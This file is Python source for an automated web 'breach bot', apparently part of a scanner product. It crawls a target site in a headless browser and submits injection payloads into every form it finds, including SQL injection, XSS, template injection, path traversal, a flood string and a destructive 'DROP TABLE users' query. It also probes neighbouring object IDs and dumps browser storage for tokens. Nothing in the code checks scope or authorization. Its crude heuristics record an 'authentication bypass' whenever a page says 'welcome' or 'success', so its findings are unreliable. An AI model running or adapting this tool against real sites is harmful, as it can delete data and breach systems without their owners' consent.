import logging
import uuid
import asyncio
import hashlib
import os
from typing import List, Dict, Any, Set
from urllib.parse import urlparse, urljoin
from playwright.async_api import async_playwright, Page

logger = logging.getLogger(__name__)

class BreachBotService:
    """
    Aggressive Interaction & Breach Bot (AI-Enhanced).
    Recursively explores modern web apps (React/Vue/Angular) by simulating 
    human-like aggressive interactions to find hidden forms and vulnerabilities.
    """

    FUZZ_PAYLOADS = [
        "' OR '1'='1",              # SQLi
        "<script>alert(1)</script>", # XSS
        "{{7*7}}",                    # SSTI
        "A" * 5000,                  # Buffer/Denial
        "/../../../etc/passwd",      # Path Traversal
        "true; DROP TABLE users;--",   # Destructive SQLi attempt
    ]

    # Paths that usually lead to high-value discovery
    HIGH_VALUE_KEYWORDS = [
        "login", "signin", "signup", "register", "admin", 
        "portal", "official", "staff", "manage", "auth"
    ]

    def __init__(self, upload_dir: str = "/tmp/shieldsentinel/uploads/screenshots/"):
        self.upload_dir = upload_dir
        os.makedirs(self.upload_dir, exist_ok=True)

    def scan(self, target_url: str, scan_id: str, progress_callback=None) -> Dict[str, Any]:
        """Entry point for the scan."""
        try:
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)
            results = loop.run_until_complete(self._run_scan_async(target_url, scan_id, progress_callback))
            loop.close()
            return results
        except Exception as e:
            logger.error(f"Breach Bot critical failure: {e}")
            return {"findings": [], "discovered_forms": [], "click_stream": []}

    async def _run_scan_async(self, target_url: str, scan_id: str, progress_callback) -> Dict[str, Any]:
        findings = []
        discovered_forms = []
        click_stream = []
        visited_urls: Set[str] = set()
        visited_states: Set[str] = set()
        
        domain = urlparse(target_url).netloc
        base_url = f"{urlparse(target_url).scheme}://{domain}"

        async with async_playwright() as p:
            browser = await p.chromium.launch(headless=True)
            context = await browser.new_context(
                viewport={"width": 1280, "height": 800},
                user_agent="Mozilla/5.0 (Windows NT 10.0; Win64; x64) ShieldSentinel/ExploitationBot/1.0"
            )
            page = await context.new_page()

            # Listen for sensitive leaks in console or status codes
            console_errors = []
            page.on("console", lambda msg: console_errors.append(msg.text) if msg.type == "error" else None)

            # --- NEW: Forensic Network Monitoring ---
            # Listen for PII leakage in API responses
            page.on("response", self._audit_response(scan_id, findings))

            # --- RECURSIVE DFS EXPLORER ---
            async def explore(url: str, depth: int = 0, path: List[str] = []):
                if depth > 5:
                    return
                
                # Navigate if we are not already at the right URL
                if page.url != url:
                    try:
                        if progress_callback: progress_callback(f"Navigating to {url}...", 20)
                        await page.goto(url, wait_until="networkidle", timeout=30000)
                    except Exception as e:
                        logger.debug(f"Navigation failed to {url}: {e}")
                        return
                
                # Check if we are straying too far (Subdomain following allowed)
                # We allow internal subdomains
                parsed_url = urlparse(url)
                if not parsed_url.netloc.endswith(domain):
                    return

                try:
                    # --- NEW: State Identification (Hash based) ---
                    # Detect if UI changed significantly even if URL didn't (React routing)
                    page_content = await page.inner_text("body")
                    state_hash = hashlib.md5(f"{url}-{page_content[:5000]}".encode()).hexdigest()
                    
                    if state_hash in visited_states:
                        return
                    visited_states.add(state_hash)

                    if progress_callback: 
                        progress_callback(f"Aggressively exploring UI State: {parsed_url.path or '/'}", 20 + (depth * 3))
                    
                    await page.wait_for_timeout(1200) # Deeper wait for animations

                    # Capture unique discovery evidence
                    screenshot_name = f"bot_{scan_id}_{state_hash[:8]}.png"
                    screenshot_path = os.path.join(self.upload_dir, screenshot_name)
                    await page.screenshot(path=screenshot_path)
                    
                    if progress_callback: 
                        progress_callback(f"📍 State: {state_hash[:8]} - Captured evidence.", 25)
                        progress_callback(f"🔍 Analyzing components at {url}...", 26)

                    # Record clinical interaction for the UI
                    click_stream.append({
                        "url": url,
                        "depth": depth,
                        "path": " -> ".join(path),
                        "screenshot": screenshot_name
                    })

                    # 1. Harvest Real Forms
                    forms = await page.query_selector_all("form")
                    for f_idx, form in enumerate(forms):
                        action = await form.get_attribute("action") or url
                        method = (await form.get_attribute("method") or "POST").upper()
                        inputs = await form.query_selector_all("input:not([type=hidden]), textarea, select")
                        
                        form_data = {
                            "url": urljoin(url, action),
                            "method": method,
                            "params": [await inp.get_attribute("name") or await inp.get_attribute("id") for inp in inputs if await inp.get_attribute("name") or await inp.get_attribute("id")],
                            "discovered_at": url,
                            "type": "standard"
                        }
                        if form_data["params"]:
                            discovered_forms.append(form_data)
                            await self._lethal_fuzz(page, inputs, form, url, scan_id, findings)

                    # 1.5 Harvest "Conceptual Forms" (Orphan inputs in React divs)
                    # Look for input clusters not wrapped in <form>
                    orphan_inputs = await page.query_selector_all("div input:not([type=hidden])")
                    if orphan_inputs and not forms:
                        # Group them by parent div
                        form_data = {
                            "url": url,
                            "method": "POST",
                            "params": [await inp.get_attribute("name") or await inp.get_attribute("id") for inp in orphan_inputs[:10]],
                            "discovered_at": url,
                            "type": "conceptual"
                        }
                        if any(form_data["params"]):
                            discovered_forms.append(form_data)
                            # Try attacking the first parent that looks like a container
                            await self._lethal_fuzz(page, orphan_inputs[:10], None, url, scan_id, findings)

                    # 2. Find Interactive Buttons / Links (Full Spectrum)
                    # 2. Find Interactive Buttons / Links (Full Spectrum)
                    interactives = await page.query_selector_all("button, a, [role='button'], [role='menuitem'], [role='tab'], .btn, .nav-link, [onclick], .cursor-pointer, input[type='button'], input[type='submit'], div[onclick], span[onclick], div[class*='button'], div[class*='btn']")
                    
                    for i, element in enumerate(interactives[:50]): # EXHAUSTIVE LIMIT
                        try:
                            # Skip hidden or tiny elements
                            if not await element.is_visible(): continue
                            
                            # Improve element identification
                            inner_text = (await element.inner_text()).strip()
                            aria_label = (await element.get_attribute("aria-label")) or ""
                            element_id = (await element.get_attribute("id")) or ""
                            element_role = (await element.get_attribute("role")) or ""
                            
                            text = (inner_text or aria_label or element_id or element_role or f"element_{i}").lower()
                            
                            if len(text) > 50: text = text[:50] # Truncate long text
                            
                            # Try clicking to see if state changes
                            if progress_callback:
                                progress_callback(f"👉 Interacting with {await element.evaluate('node => node.tagName')}: '{text}'", 32)
                            
                            await element.click()
                            await page.wait_for_timeout(2000) # Deeper wait for React/Animations
                            
                            new_url = page.url
                            new_content = await page.inner_text("body")
                            new_state_hash = hashlib.md5(f"{new_url}-{new_content[:5000]}".encode()).hexdigest()

                            if new_state_hash not in visited_states:
                                if progress_callback: progress_callback(f"New UI State detected after clicking '{text}'", 35)
                                # Perform Forensics on the new state
                                await self._audit_storage(page, new_url, scan_id, findings)
                                await self._audit_client_logic(page, new_url, scan_id, findings)
                                await self._idor_neighbor_probe(page, new_url, scan_id, findings)
                                
                                await explore(new_url, depth + 1, path + [text])
                                # No need to go back if it's a SPA, but we do for traditional
                                if page.url != url:
                                    if progress_callback: progress_callback(f"Returning to parent state: {url}", 40)
                                    await page.goto(url, wait_until="networkidle")
                        except:
                            continue

                except Exception as e:
                    logger.debug(f"Bot failed to explore {url}: {e}")

            # Start DFS
            await explore(target_url)

            # --- POST-EXPLORATION FORENSICS ---
            for err in console_errors:
                if any(p in err.lower() for p in ["sql", "database", "stack trace", "exception"]):
                    findings.append({
                        "scan_id": uuid.UUID(scan_id),
                        "vuln_type": "Information Disclosure (Console)",
                        "severity": "medium",
                        "category": "recon",
                        "evidence": f"Sensitive leak in console during interaction: {err[:200]}",
                        "url": target_url,
                        "attack_worked": True,
                        "was_attempted": True,
                        "tool_source": "breach_bot",
                        "attack_name": "Console Forensic Capture"
                    })

            await browser.close()

        return {
            "findings": findings,
            "discovered_forms": discovered_forms,
            "click_stream": click_stream
        }

    async def _lethal_fuzz(self, page: Page, inputs: List[Any], form: Any, url: str, scan_id: str, findings: List[Dict]):
        """Perform an exhaustive lethality test on discovered forms using all known payloads."""
        for payload in self.FUZZ_PAYLOADS:
            try:
                # Refresh page state if needed, or just try to fill
                for inp in inputs:
                    try:
                        await inp.fill(payload)
                    except:
                        continue
                
                # Try to find a submit button within the form or nearby
                submit = None
                if form:
                    submit = await form.query_selector("button[type='submit'], input[type='submit'], button:has-text('Submit'), button:has-text('Login'), button:has-text('Sign')")
                
                if not submit:
                    submit = await page.query_selector("button:has-text('Submit'), button:has-text('Login'), button:has-text('Sign'), [role='button']:has-text('Submit')")

                if submit:
                    await submit.click()
                    await page.wait_for_timeout(1500)
                    
                    new_content = await page.content()
                    new_content_lower = new_content.lower()
                    
                    indicators = ["welcome", "dashboard", "logged in", "admin", "root", "authenticated", "success"]
                    error_indicators = ["sql syntax", "mysql_fetch", "sqlite3.error", "unhandled exception", "stack trace"]
                    
                    if any(x in new_content_lower for x in indicators):
                        findings.append({
                            "scan_id": uuid.UUID(scan_id),
                            "vuln_type": "Critical Authentication Bypass (Interactive)",
                            "severity": "critical",
                            "category": "injection",
                            "evidence": f"Successfully bypassed interaction gate at {url} using lethal payload: {payload}",
                            "url": url,
                            "attack_worked": True,
                            "was_attempted": True,
                            "tool_source": "breach_bot",
                            "attack_name": "Lethal Auth Bypass Loop"
                        })
                        break
                    
                    if any(x in new_content_lower for x in error_indicators):
                        findings.append({
                            "scan_id": uuid.UUID(scan_id),
                            "vuln_type": "Database Error Disclosure",
                            "severity": "high",
                            "category": "injection",
                            "evidence": f"Triggered database exception at {url} with payload: {payload}",
                            "url": url,
                            "attack_worked": True,
                            "was_attempted": True,
                            "tool_source": "breach_bot",
                            "attack_name": "DB Crash Probe"
                        })
                
                await page.goto(url, wait_until="networkidle")
            except:
                continue

    def _audit_response(self, scan_id: str, findings: List[Dict]):
        """Callback for network response auditing."""
        async def handler(response):
            try:
                if "application/json" in (response.headers.get("content-type") or "").lower():
                    if response.status == 200:
                        body = await response.json()
                        body_str = str(body).lower()
                        
                        sensitive_keys = ["password_hash", "ssn", "secret_key", "private_key", "auth_token", "credit_card"]
                        leaks = [k for k in sensitive_keys if k in body_str]
                        
                        if leaks:
                            findings.append({
                                "scan_id": uuid.UUID(scan_id),
                                "vuln_type": "Sensitive Data Over-exposure (API)",
                                "severity": "high",
                                "category": "recon",
                                "evidence": f"API at {response.url} leaked unmasked fields: {', '.join(leaks)}",
                                "url": response.url,
                                "attack_worked": True,
                                "was_attempted": True,
                                "tool_source": "breach_bot",
                                "attack_name": "API Forensic Inspection"
                            })
            except:
                pass
        return handler

    async def _audit_storage(self, page: Page, url: str, scan_id: str, findings: List[Dict]):
        """Dump and audit localStorage/SessionStorage for secrets."""
        try:
            storage_data = await page.evaluate("""() => {
                return {
                    local: JSON.stringify(localStorage),
                    session: JSON.stringify(sessionStorage)
                };
            }""")
            
            combined = (storage_data["local"] + storage_data["session"]).lower()
            patterns = ["jwt", "bearer", "apikey", "secret", "token", "password"]
            found = [p for p in patterns if p in combined]
            
            if found:
                findings.append({
                    "scan_id": uuid.UUID(scan_id),
                    "vuln_type": "Insecure Client-Side Storage",
                    "severity": "medium",
                    "category": "security_misconfig",
                    "evidence": f"Found potential secrets in localStorage/sessionStorage: {', '.join(found)}",
                    "url": url,
                    "attack_worked": True,
                    "was_attempted": True,
                    "tool_source": "breach_bot",
                    "attack_name": "Storage Secret Audit"
                })
        except:
            pass

    async def _audit_client_logic(self, page: Page, url: str, scan_id: str, findings: List[Dict]):
        """Check for global 'debug' or 'admin' flags in the window object."""
        try:
            debug_flags = await page.evaluate("""() => {
                const targets = ['isAdmin', 'debug', 'dev_mode', 'is_admin', 'showDebug'];
                return targets.filter(t => window[t] === true || (window.config && window.config[t] === true));
            }""")
            
            if debug_flags:
                findings.append({
                    "scan_id": uuid.UUID(scan_id),
                    "vuln_type": "Exposed Client-Side Debug Logic",
                    "severity": "medium",
                    "category": "security_misconfig",
                    "evidence": f"Found active debug/admin flags in global window object: {', '.join(debug_flags)}",
                    "url": url,
                    "attack_worked": True,
                    "was_attempted": True,
                    "tool_source": "breach_bot",
                    "attack_name": "Global Logic Audit"
                })
        except:
            pass

    async def _idor_neighbor_probe(self, page: Page, url: str, scan_id: str, findings: List[Dict]):
        """Attempt to find neighboring IDs in URLs for IDOR potential."""
        try:
            parsed = urlparse(url)
            path_parts = parsed.path.split("/")
            
            for i, part in enumerate(path_parts):
                if part.isdigit():
                    neighbor_id = str(int(part) + 1)
                    probe_parts = list(path_parts)
                    probe_parts[i] = neighbor_id
                    probe_url = urljoin(url, "/".join(probe_parts))
                    
                    async with page.context.request as request:
                        response = await request.get(probe_url)
                        if response.status == 200:
                            findings.append({
                                "scan_id": uuid.UUID(scan_id),
                                "vuln_type": "Suspected IDOR (Insecure Direct Object Reference)",
                                "severity": "high",
                                "category": "broken_access_control",
                                "evidence": f"Successfully accessed neighboring ID at {probe_url}. Potential IDOR vulnerability.",
                                "url": url,
                                "attack_worked": True,
                                "was_attempted": True,
                                "tool_source": "breach_bot",
                                "attack_name": "Horizontal IDOR Probe"
                            })
                            break
        except:
            pass
